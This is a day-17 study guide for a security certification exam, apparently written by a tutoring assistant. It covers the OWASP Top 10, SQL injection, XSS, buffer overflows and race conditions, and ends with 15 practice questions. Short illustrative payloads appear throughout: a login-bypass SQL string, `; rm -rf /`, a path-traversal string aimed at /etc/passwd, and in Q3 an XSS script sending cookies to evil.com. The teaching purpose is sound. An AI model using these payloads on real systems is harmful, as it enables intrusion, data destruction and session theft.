# Day 17 of 22 — Application Vulnerabilities: OWASP Top 10, SQLi, XSS, Buffer Overflow, Race Conditions

**📅 June 24, 2026 | ⏳ 6 days until your exam (June 30)**

---

## BRIEFING

### Why This Domain Matters
D2 (Threats & Vulnerabilities) is your STRONGEST domain at 86% — but application-layer attacks are a dense sub-topic that the exam loves to test with scenario-based traps. You can push this even higher today.

---

## KEY CONCEPTS

### OWASP Top 10 (2021 — what the exam references)

| Rank | Name | Quick Definition |
|------|------|-----------------|
| A01 | Broken Access Control | Users can act outside intended permissions |
| A02 | Cryptographic Failures | Weak/missing encryption (formerly "Sensitive Data Exposure") |
| A03 | Injection | Untrusted data sent to interpreter (SQLi, command injection) |
| A04 | Insecure Design | Missing security controls in the design phase |
| A05 | Security Misconfiguration | Default creds, open cloud storage, unnecessary services |
| A06 | Vulnerable & Outdated Components | Unpatched libraries, frameworks, OS |
| A07 | ID & Authentication Failures | Brute force, credential stuffing, weak sessions |
| A08 | Software & Data Integrity Failures | Unsigned updates, insecure CI/CD pipelines |
| A09 | Security Logging & Monitoring Failures | No alerting, logs not reviewed |
| A10 | SSRF | Server-Side Request Forgery — server fetches attacker-controlled URLs |

**🧠 Mnemonic (A01–A10):** "**B**roken **C**rypto **I**njection **I**nsecure **S**ecurity **V**ulnerable **I**D **S**oftware **L**ogging **S**SRF" → **BC IISVID SLS**  
Or just remember: **Broken Access Control is #1** (it moved up from #5 in 2017 — this is a common exam fact).

---

### SQL Injection (SQLi)

**What it is:** Attacker injects SQL commands into an input field that gets executed by the database.

**Classic payload:** `' OR '1'='1` — bypasses login by making the WHERE clause always true.

**Types:**
- **In-band SQLi** — results returned directly in the HTTP response
- **Blind SQLi** — no direct output; attacker infers data from app behavior (true/false responses or time delays)
- **Error-based** — forces DB errors to reveal info
- **Time-based blind** — uses `SLEEP()` delays to infer results

**Prevention:** Parameterized queries (prepared statements) — the #1 answer the exam wants. Input validation and WAF are secondary.

**CompTIA trap:** The exam may offer "input validation" as an answer — it's good but NOT as effective as parameterized queries against SQLi.

---

### Cross-Site Scripting (XSS)

**What it is:** Attacker injects malicious scripts into web pages viewed by other users.

**Three types — know them cold:**

| Type | How it Works | Persistence |
|------|-------------|-------------|
| **Stored (Persistent)** | Script saved to DB, runs for all visitors | Persistent |
| **Reflected (Non-persistent)** | Script in URL, runs only when victim clicks link | Not persistent |
| **DOM-based** | Script manipulates the DOM client-side; never hits server | Client-side |

**What it enables:** Session hijacking (stealing cookies), credential harvesting, defacement, drive-by downloads.

**Prevention:** Output encoding / escaping, Content Security Policy (CSP), HTTPOnly cookie flag (prevents JS from reading cookies).

**🧠 Memory hook:** **S**tored = **S**erver saves it. **R**eflected = **R**eturned in response. **D**OM = **D**ocument Object Model (client only).

---

### Buffer Overflow

**What it is:** Writing more data to a buffer than it can hold, overwriting adjacent memory — can allow arbitrary code execution.

**Key variants:**
- **Stack overflow** — overwrites the return address on the stack → redirects execution
- **Heap overflow** — corrupts heap memory (harder to exploit, but more flexible)
- **Integer overflow** — arithmetic wraps around max value, producing unexpected results

**Why it matters for the exam:** Buffer overflow = classic memory corruption attack. Often associated with older C/C++ code.

**Prevention:** Input validation, bounds checking, safe languages (Rust, Java), DEP (Data Execution Prevention), ASLR (Address Space Layout Randomization), stack canaries.

**🧠 Hook:** Buffer overflow → ASLR + DEP = the two hardware/OS-level mitigations. Stack canary = software detection (detects overflow before return).

---

### Race Conditions

**What it is:** Security flaw that occurs when a system's behavior depends on the sequence or timing of uncontrollable events.

**TOCTOU (Time-of-Check to Time-of-Use):** The classic race condition — attacker modifies a resource between when it's checked and when it's used.

**Example:** App checks if user has permission, then performs the action. Attacker swaps the file between the check and the use.

**Prevention:** Atomic operations, mutex/locks, file locking, proper transaction handling.

---

### Other Application Vulns to Know

| Vulnerability | Key Point |
|--------------|-----------|
| **Command Injection** | Like SQLi but against OS commands — `; rm -rf /` |
| **LDAP Injection** | Same concept as SQLi but against LDAP directory services |
| **XML Injection / XXE** | Malicious XML entities that read local files or trigger SSRF |
| **CSRF** | Cross-Site Request Forgery — tricks authenticated user's browser into making unwanted requests |
| **Directory Traversal** | `../../etc/passwd` — navigates outside web root |
| **Insecure Direct Object Reference (IDOR)** | Changing `user_id=123` to `user_id=124` to access another user's data |
| **Clickjacking** | UI redress attack — transparent iframe over legitimate button |

**CSRF vs XSS distinction (common trap):**
- **XSS** = attacker injects script that runs in victim's browser
- **CSRF** = attacker tricks victim's browser into making a request the victim didn't intend
- Prevention: XSS → output encoding. CSRF → anti-CSRF tokens, SameSite cookie attribute.

---

## EXAM TIPS

**🎯 Tip 1 — Parameterized queries vs. input validation:**  
The exam almost always prefers **parameterized queries** over input validation for SQLi. Input validation alone can be bypassed; prepared statements structurally separate code from data.

**🎯 Tip 2 — XSS type identification from scenario:**  
If a scenario says "a malicious link is sent via email and executes when clicked" → **Reflected XSS**.  
If "a comment on a forum executes code for all viewers" → **Stored XSS**.  
If "the script never reaches the server" → **DOM-based XSS**.

**🎯 Tip 3 — TOCTOU is ALWAYS a race condition:**  
Whenever you see "time-of-check" or "time-of-use" in an answer option, that IS the answer to "what type of race condition is this?" Don't second-guess it.

---

## PRACTICE TEST — Day 17

*Today's focus: ~9 questions on Application Vulnerabilities + ~6 review questions on past weak areas (D5 Governance, D1 Controls, deception tech, IR).*

---

**Q1.** A developer builds a login form where the username field directly concatenates user input into a SQL query string. An attacker enters `admin'--` and gains access without a password. What is the BEST remediation?

- A) Implement a Web Application Firewall (WAF)
- B) Use parameterized queries / prepared statements
- C) Enable input validation on the username field
- D) Hash all passwords with bcrypt

---

**Q2.** A security analyst reviews logs and finds that a malicious script was stored in a product review field on an e-commerce site. Every customer who views that product page has their session cookie stolen. What type of attack is this?

- A) Reflected XSS
- B) DOM-based XSS
- C) Stored XSS
- D) CSRF

---

**Q3.** An attacker sends a phishing email to a victim with a link: `https://bank.com/search?q=<script>document.location='https://evil.com?c='+document.cookie</script>`. The script executes only when the victim clicks the link. What type of attack is this?

- A) Stored XSS
- B) Reflected XSS
- C) SQL Injection
- D) Clickjacking

---

**Q4.** A web application checks whether a file exists before opening it for read access. An attacker replaces the file with a symlink to `/etc/shadow` between the check and the open operation. What vulnerability is being exploited?

- A) Buffer overflow
- B) Race condition (TOCTOU)
- C) Directory traversal
- D) Command injection

---

**Q5.** A legacy C application crashes when a user submits a 5,000-character string to a 256-byte input field. An attacker exploits this to redirect program execution to shellcode. Which attack does this BEST describe?

- A) Integer overflow
- B) Heap spray
- C) Stack-based buffer overflow
- D) Use-after-free

---

**Q6.** An organization wants to prevent attackers from executing malicious code placed in the stack or heap memory. Which TWO mitigations DIRECTLY address this? (Select all that apply in your answer, e.g. "6-AC")

- A) Address Space Layout Randomization (ASLR)
- B) Parameterized queries
- C) Data Execution Prevention (DEP)
- D) Content Security Policy (CSP)

---

**Q7.** A web application returns a detailed SQL error message: `ORA-00933: SQL command not properly ended`. An attacker uses this information to build a more precise attack. Which type of SQLi technique is this enabling?

- A) Blind SQLi
- B) Time-based SQLi
- C) Error-based SQLi
- D) Second-order SQLi

---

**Q8.** A user is tricked into clicking what appears to be a "Play Video" button, but an invisible iframe positioned over it actually submits a money transfer form on their banking site. The user is already authenticated to the bank. What attack is this?

- A) CSRF
- B) XSS
- C) Clickjacking
- D) Reflected XSS

---

**Q9.** A penetration tester enters `../../../../etc/passwd` into a file download parameter and successfully retrieves the server's password file. What vulnerability was exploited?

- A) Command injection
- B) IDOR (Insecure Direct Object Reference)
- C) Directory traversal
- D) SSRF

---

**Q10.** A security engineer is reviewing OWASP Top 10 (2021) and notes that the #1 ranked vulnerability involves users performing actions on resources they shouldn't have access to. What is this category?

- A) Injection
- B) Broken Access Control
- C) Security Misconfiguration
- D) Identification and Authentication Failures

---

**Q11.** *(Review — D5 Governance)* An organization documents the acceptable use of company laptops, consequences of violations, and references NIST SP 800-53 as its control framework. What document type is this MOST likely?

- A) Standard
- B) Guideline
- C) Procedure
- D) Policy

---

**Q12.** *(Review — D5 Risk)* A company determines that a server has an ARO of 2 (fails twice per year) and an SLE of $15,000. What is the ALE?

- A) $7,500
- B) $15,000
- C) $30,000
- D) $45,000

---

**Q13.** *(Review — D1 Deception)* A security team places a realistic-looking Word document named `Q4_Salaries.docx` on a file share. The document contains a tracking beacon. When an insider threat opens it, the SOC is alerted. What deception technology is this?

- A) Honeypot
- B) Honeynet
- C) Honeyfile
- D) Honey token

---

**Q14.** *(Review — D4 IR)* During an incident, a security analyst captures a full memory dump and disk image of a compromised server before taking it offline. The analyst hashes both captures immediately. What forensic principle does the hashing PRIMARILY support?

- A) Order of volatility
- B) Legal hold
- C) Chain of custody / integrity verification
- D) Preservation of evidence

---

**Q15.** *(Review — D1 Controls)* After a data breach, an organization cannot afford to fix the root cause vulnerability immediately. Instead, they implement additional logging and monitoring to detect exploitation attempts. What type of control is this?

- A) Corrective
- B) Compensating
- C) Directive
- D) Detective

---

## YOUR MOVE

**Reply with your answers** (e.g., `1-B, 2-C, 3-B...`) **and I'll grade you instantly** — full explanations for every wrong answer, updated domain estimates, and a focus list for tomorrow's D5+D1 re-drill (Day 18).

---

*6 days out. Application vulnerabilities are testable every year. Nail the SQLi/XSS/buffer overflow distinctions and you're gold. 💪*
